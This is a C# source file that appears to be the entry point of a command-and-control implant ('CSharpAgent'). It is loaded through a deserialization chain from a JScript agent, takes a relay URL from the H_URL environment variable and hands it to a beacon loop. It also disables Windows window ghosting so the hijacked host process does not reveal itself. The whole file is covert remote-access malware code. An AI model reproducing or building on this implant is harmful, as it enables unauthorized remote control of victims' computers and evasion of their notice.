using System;
using System.Runtime.InteropServices;

namespace CSharpAgent
{
    // The deserialization entry point (COM-visible; the C2's entry-class finder takes the
    // FIRST public class, so this must stay first). H_URL set → agent mode: Beacon.Run()
    // parks this thread and returns only on a fatal transport failure, unwinding back into
    // the JScript agent underneath. H_URL unset → return, nothing to beacon.
    [ComVisible(true)]
    public class Program
    {
        static Program()
        {
            Main();
        }

        // The EXE entry point calls Main AFTER the static ctor already did; the guard runs
        // the body exactly once either way (the ctor's call is the deserialization path's
        // only entry).
        static bool _entered;

        static void Main()
        {
            if (_entered) return;
            _entered = true;

#if DEBUG
            Logger.Info("[1] Starting program execution");
#endif

            var beaconUrl = Environment.GetEnvironmentVariable("H_URL");
            if (string.IsNullOrEmpty(beaconUrl))
            {
#if DEBUG
                Logger.Info("[exit] no H_URL - nothing to beacon, returning. Launch from a shell that has it: set H_URL=ws://<relay>/ && csharp-agent-<net2>-<arch>.exe");
#endif
                return;
            }

#if DEBUG
            Logger.Info("[2] H_URL {0}", beaconUrl);
#endif

            // A URL never legitimately carries control/format chars or edge whitespace:
            // Identity.WireSafe(char) keeps the strict low-byte rule for it (the identity
            // header VALUES follow the looser HttpHeaders.IsValue - non-ASCII rides as UTF-8).
            var wireUrl = beaconUrl.Trim();
            for (var i = wireUrl.Length - 1; i >= 0; i--)
            {
                if(!Identity.WireSafe(wireUrl[i])) wireUrl = wireUrl.Remove(i, 1);
            }
            if (wireUrl.Length == 0)
            {
#if DEBUG
                Logger.Info("[exit] H_URL blank - carried only whitespace/control chars, nothing to beacon");
#endif
                return;
            }

            // This is the host's interface thread when the chain loaded us, and Run never returns
            // it: once the native upgrade rides it too, its windows pump nothing for good. Ghosting
            // goes off first - a window that stopped pumping is ghosted, and its ghost is an unowned
            // window with a taskbar button (HostWindow). The switch stays outside the log's guard.
            bool ghostingOff = HostWindow.DisableGhosting();
#if DEBUG
            Logger.Info("[host] window ghosting {0}", ghostingOff ? "off" : "left on - user32 did not answer");
#endif
            Beacon.Run(wireUrl);
#if DEBUG
            Logger.Info("[exit] Run returned - a fatal transport/protocol exit (see the last [exit] " +
                "line above this one, if any). Process ends; the JScript agent underneath " +
                "resumes when this run was a deserialization.");
#endif

        }
    }
}
